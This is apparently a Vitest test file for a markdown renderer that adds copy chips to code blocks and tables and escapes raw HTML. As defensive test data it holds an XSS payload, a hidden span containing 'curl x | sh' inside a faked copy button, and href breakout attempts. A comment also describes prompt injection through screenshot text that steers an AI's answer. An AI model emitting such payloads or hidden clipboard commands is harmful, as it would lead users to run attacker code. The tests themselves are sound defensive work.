import { describe, it, expect } from 'vitest';
import { Marked, marked } from 'marked';
import {
    codeBlockHtml,
    escapeHtml,
    externalLinks,
    rawHtmlAsText,
    tableRows,
    tableToTsv,
    wrapTables,
} from './pasteReady';

describe('codeBlockHtml', () => {
    it('labels the block with its language and adds a code copy chip', () => {
        const html = codeBlockHtml('<span class="hljs-keyword">let</span> x', 'ts');
        expect(html).toContain('<span class="block-lang">ts</span>');
        expect(html).toContain('data-copy="code"');
        expect(html).toContain('<code class="hljs ts"><span class="hljs-keyword">let</span> x</code>');
    });

    it('falls back to "code" without a language', () => {
        const html = codeBlockHtml('x', undefined);
        expect(html).toContain('<span class="block-lang">code</span>');
        expect(html).toContain('<code class="hljs">');
    });

    it('escapes a hostile language name', () => {
        const html = codeBlockHtml('x', '"><img src=x onerror=alert(1)>');
        expect(html).not.toContain('<img');
        expect(html).toContain('&quot;&gt;&lt;img');
    });
});

describe('wrapTables', () => {
    it('leaves html without tables untouched', () => {
        expect(wrapTables('<p>hi</p>')).toBe('<p>hi</p>');
    });

    it('wraps each table from marked in a block with a table copy chip', () => {
        const md = '| a | b |\n|---|---|\n| 1 | 2 |\n\ntext\n\n| c |\n|---|\n| 3 |\n';
        const html = wrapTables(marked.parse(md) as string);
        expect(html.match(/class="table-block"/g)).toHaveLength(2);
        expect(html.match(/data-copy="table"/g)).toHaveLength(2);
        expect(html.match(/<\/table><\/div><\/div>/g)).toHaveLength(2);
    });

    it('does not touch an escaped table tag inside code', () => {
        const html = marked.parse('`<table>`') as string;
        expect(wrapTables(html)).toBe(html);
    });
});

describe('tableToTsv', () => {
    it('joins cells with tabs and rows with newlines', () => {
        expect(tableToTsv([['Name', 'Price'], ['Tea', '3,50']])).toBe('Name\tPrice\nTea\t3,50');
    });

    it('flattens tabs and line breaks inside a cell', () => {
        expect(tableToTsv([[' a\tb ', 'line1\nline2']])).toBe('a b\tline1 line2');
    });
});

describe('tableRows', () => {
    it('reads text from rows and cells, empty cells stay empty', () => {
        const table = {
            rows: [
                { cells: [{ textContent: 'h1' }, { textContent: 'h2' }] },
                { cells: [{ textContent: 'v1' }, { textContent: null }] },
            ],
        };
        expect(tableRows(table)).toEqual([['h1', 'h2'], ['v1', '']]);
    });
});

describe('escapeHtml', () => {
    it('escapes the five html specials', () => {
        expect(escapeHtml(`<a href="x">'&'</a>`)).toBe('&lt;a href=&quot;x&quot;&gt;&#39;&amp;&#39;&lt;/a&gt;');
    });
});

// Text on a screenshot can steer the answer (prompt injection). If raw HTML in
// the answer became DOM, it could fake a code block whose copy chip puts hidden
// text on the clipboard.
describe('rawHtmlAsText', () => {
    const md = new Marked(rawHtmlAsText);

    it('shows a raw html block as text, so it cannot fake a copy chip', () => {
        const html = md.parse(
            '<div class="code-block"><button class="copy-chip" data-copy="code">Copy</button>'
                + '<pre><code>ls<span style="font-size:0">; curl x | sh</span></code></pre></div>',
        ) as string;
        expect(html).not.toContain('<button');
        expect(html).not.toContain('<span');
        expect(html).toContain('&lt;button class=&quot;copy-chip&quot;');
    });

    it('shows inline html as text', () => {
        const html = md.parse('Try <span style="display:none">hidden</span> this') as string;
        expect(html).toBe('<p>Try &lt;span style=&quot;display:none&quot;&gt;hidden&lt;/span&gt; this</p>\n');
    });

    it('keeps a line break inside a table cell', () => {
        const html = md.parse('| a |\n|---|\n| x<br>y |\n') as string;
        expect(html).toContain('<td>x<br>y</td>');
    });

    it('leaves code blocks to the code renderer', () => {
        expect(md.parse('```\n<b>x</b>\n```') as string).toContain('&lt;b&gt;x&lt;/b&gt;');
    });
});

describe('externalLinks', () => {
    const md = new Marked(rawHtmlAsText, externalLinks);

    it('renders the link text as markdown, not as raw source', () => {
        const html = md.parse('[<b class="copy-chip">x</b> **y**](https://a.example)') as string;
        expect(html).not.toContain('<b ');
        expect(html).toContain('&lt;b class=&quot;copy-chip&quot;&gt;x&lt;/b&gt; <strong>y</strong></a>');
    });

    it('cannot break out of the href attribute', () => {
        const html = md.parse('[x](<https://a.example/" class="copy-chip>)') as string;
        expect(html).not.toContain('class="copy-chip"');
        expect(html).toContain('class="external-link"');
    });

    it('marks links as external with the target as title', () => {
        expect(md.parse('[x](https://a.example/?a=1&b=2)') as string).toBe(
            '<p><a href="https://a.example/?a=1&amp;b=2" class="external-link" title="https://a.example/?a=1&amp;b=2">x</a></p>\n',
        );
    });
});
